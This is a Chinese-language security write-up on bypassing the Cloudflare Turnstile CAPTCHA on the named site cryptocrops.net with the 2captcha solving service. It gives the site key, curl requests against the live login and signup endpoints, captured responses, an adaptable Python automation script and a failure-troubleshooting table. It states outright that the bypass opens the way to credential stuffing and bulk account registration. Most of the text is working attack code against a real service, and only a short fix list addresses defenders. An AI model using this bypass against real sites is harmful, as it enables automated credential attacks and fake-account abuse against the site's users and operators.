# cryptocrops.net Turnstile 人机校验绕过（第三方打码服务）

## 结论

后端对 Turnstile 只做「token 是否有效」的单点校验，不绑定来源 IP / UA / 浏览器行为 / 求解耗时，
因此 2captcha 这类打码服务解出的 token 被直接接受。验证码失效后：
- 登录面退回为纯口令校验 + 可能存在但未验证的限速 → 可用于自动化撞库；
- 注册面退回为「邮箱可收信」一个门槛 → 可用于批量注册。

注意边界：本条**不是账号接管**，只是把「人机校验」这一道自动化门槛消除。
实际接管仍需口令或邮箱验证链路配合。

## 前置条件

- 目标可达（Cloudflare 前置不影响：Turnstile 走前端 JS + 后端 siteverify，不在 CF WAF 层拦截 curl）。
- 一个 2captcha 或同类 Turnstile 打码服务账号（本次余额 $39，单次 Turnstile 约几分钱）。
- 请求必须带 `Origin: https://<目标>`（缺了会被后端/CORS 处理掉）。

## 步骤 0：取 sitekey 与开关（零凭据）

```
GET https://cryptocrops.net/api/auth/config
Accept: application/json
```

回显（关键字段）：

```json
{
  "turnstile": { "enabled": true, "site_key": "0x4AAAAAAE8SO-yZVCky9wK7" },
  "login_captcha": { "enabled": true }
}
```

判据：`turnstile.enabled=true` 且有 site_key ⇒ 登录/注册接口确实启用了服务端校验。

## 步骤 1：负向对照（不带 token 必须被拦）

```
curl -sS -i --http1.1 -X POST https://cryptocrops.net/api/auth/login \
  -H 'Origin: https://cryptocrops.net' \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe-test@example.com","password":"WrongPass123"}'
```

回显：

```
HTTP/1.1 403
{"error":"BOT_CHECK_FAILED","message":"The security check expired or was rejected."}
```

## 步骤 2：用打码服务求解同一 sitekey

2captcha 参数：

```
method=turnstile
sitekey=0x4AAAAAAE8SO-yZVCky9wK7
pageurl=https://cryptocrops.net/login/
action=login
```

返回的 token 形如 `1.<payload>.<suffix>`。

要点：
- `action` 必须与前端 `turnstile.render({action: "login"})` 一致，CF siteverify 会比对 action。
- `pageurl` 用前端实际承载验证码的页面（域必须一致）。
- token 一次性，约 300 秒有效，**每次尝试重新求解**，不要缓存复用。

## 步骤 3：带求解结果重放（正向）

```
curl -sS -i --http1.1 -X POST https://cryptocrops.net/api/auth/login \
  -H 'Origin: https://cryptocrops.net' \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe-test@example.com","password":"WrongPass123","captcha_provider":"turnstile","captcha_token":"<SOLVED_TOKEN>"}'
```

回显：

```
HTTP/1.1 401
{"error":"INVALID_CREDENTIALS","message":"The email or password is incorrect."}
```

判据（按强弱排序）：
1. `403 BOT_CHECK_FAILED` → `401 INVALID_CREDENTIALS`：服务端已越过人机校验、进入口令校验，**绕过成立**。
2. 若口令正确则同一请求直接返回 200 + 会话凭据。

本次成功请求的 body 同时带了 `captcha_provider` 与 `captcha_token` 两个字段；
未逐一验证只带 `captcha_token` 是否也生效（照抄两个字段最稳）。

## 步骤 4：注册侧同样适用

```
# ① 先按 config 下发建立会话，拿到 cc_registration_v1 cookie
curl -sS -c jar.txt https://cryptocrops.net/api/auth/config -H 'Accept: application/json'

# ② 用 /signup/ 的 pageurl 求解（action 取前端 signup 渲染时的值，本次以 cdata 提交）
#    2captcha: method=turnstile, sitekey=<同上>, pageurl=https://cryptocrops.net/signup/

# ③ 带 cookie + token 注册
curl -sS -i -b jar.txt -X POST https://cryptocrops.net/api/auth/signup \
  -H 'Origin: https://cryptocrops.net' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<可控邮箱>","password":"<口令>","captcha_provider":"turnstile","captcha_token":"<SOLVED_TOKEN>"}'
```

回显：

```
HTTP/1.1 202
{"authenticated":false,"verification_required":true}
```

对照：不带 `cc_registration_v1` cookie 的同一请求 → `403 BOT_CHECK_FAILED`。
说明注册面除了 token 还绑了一个会话 cookie，但该 cookie 是 config 接口匿名下发的，不构成真实门槛。

`202 verification_required` 表示注册请求已被接受、进入邮箱验证环节，此时才真正需要收信。

## 参考实现（Python，伪代码级，可直接改）

```python
import time, json, requests

BASE = "https://cryptocrops.net"
S = requests.Session()
S.headers.update({
    "Accept": "application/json",
    "Origin": BASE,
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
})

cfg = S.get(f"{BASE}/api/auth/config", timeout=20).json()
sitekey = cfg["turnstile"]["site_key"]

def solve_turnstile(sitekey, pageurl, action, apikey, timeout=180):
    """2captcha in.php / res.php 流程，返回 token 或 None"""
    r = requests.post("https://2captcha.com/in.php", data={
        "key": apikey, "method": "turnstile",
        "sitekey": sitekey, "pageurl": pageurl, "action": action, "json": 1,
    }, timeout=30).json()
    if r.get("status") != 1:
        raise RuntimeError(r)
    cid = r["request"]
    deadline = time.time() + timeout
    while time.time() < deadline:
        time.sleep(5)
        q = requests.get("https://2captcha.com/res.php", params={
            "key": apikey, "action": "get", "id": cid, "json": 1,
        }, timeout=30).json()
        if q.get("status") == 1:
            return q["request"]
        if q.get("request") != "CAPCHA_NOT_READY":
            raise RuntimeError(q)
    return None

token = solve_turnstile(sitekey, f"{BASE}/login/", "login", "<2CAPTCHA_KEY>")

r = S.post(f"{BASE}/api/auth/login", json={
    "email": "probe-test@example.com",
    "password": "WrongPass123",
    "captcha_provider": "turnstile",
    "captcha_token": token,
}, timeout=20)
print(r.status_code, r.text)
# 期望：401 {"error":"INVALID_CREDENTIALS"}  → 验证码已被绕过
```

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 一直 403 BOT_CHECK_FAILED | token 已用过 / 超过 ~300s / pageurl 或 action 与前端 render 不一致 |
| 403 且无 JSON body | 缺 `Origin` 头，或 UA 被 CF 边缘拦（补浏览器 UA） |
| 400/422 参数错误 | body 里 `captcha_provider` 字段名写错；不同站可能叫 `turnstile_token` / `captchaToken`，以 `/api/auth/config` 或前端 bundle 为准 |
| 注册 403 但登录能过 | 注册侧还要求 config 下发的 `cc_registration_v1` cookie，先 GET config 并入 cookie jar |
| 解出的 token 每次都被拒 | sitekey 已轮换（config 每次可能下发不同 site_key / secret），重新拉 config |

## 修复建议（给防守方）

- siteverify 时绑定客户端 IP 与 session，校验 hostname 与 action；
- 对同一 IP/账号的失败次数做服务端计数与指数退避（当前未观察到限速证据）；
- 注册面不要把「可匿名获取的 cookie」当作第二因子。

## 未完成 / 未验证部分

- 未取得任何有效口令，未完成账号接管；
- 未实测登录接口的失败次数限制（是否 429/锁定），因此"可撞库"按"验证码门槛已消除"表述，未量化速率上限；
- 注册侧 `202 verification_required` 之后的邮箱验证链路本次未继续推进。
